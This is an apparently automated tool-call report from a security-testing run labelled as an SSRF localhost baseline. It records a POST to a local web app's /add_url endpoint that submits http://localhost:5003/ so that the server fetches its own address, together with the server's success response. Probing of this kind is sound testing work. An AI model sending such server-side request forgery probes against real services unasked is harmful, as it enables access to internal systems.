# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: ssrf_test_localhost_baseline
- **Call ID**: 3EOtSPLErjraWtryl81MQKgtH8a

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://localhost:5003/
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/add_url
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_url)
[info] request packet (282 bytes):
POST /add_url HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 36
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2Flocalhost%3A5003%2F
[info] remote 127.0.0.1:5003 is open
[info] dns: 173ns, connect: 201.059µs, server: 62.031296ms, total: 73.367349ms
[info] response: HTTP/1.1 200 OK (body size: 125)
[info] request packet [size:282] saved to /home/djx/yakit-projects/temp/http-request-585447850.txt
[info] response packet [size:291] saved to /home/djx/yakit-projects/temp/http-response-2546295281.txt
[info] response packet (291 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 29 May 2026 13:30:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 125

{
  "message": "URL status was checked and returned 200 status, Saved successfully!",
  "redirect": "/",
  "success": true
}

``````````

## STDERR

(empty)
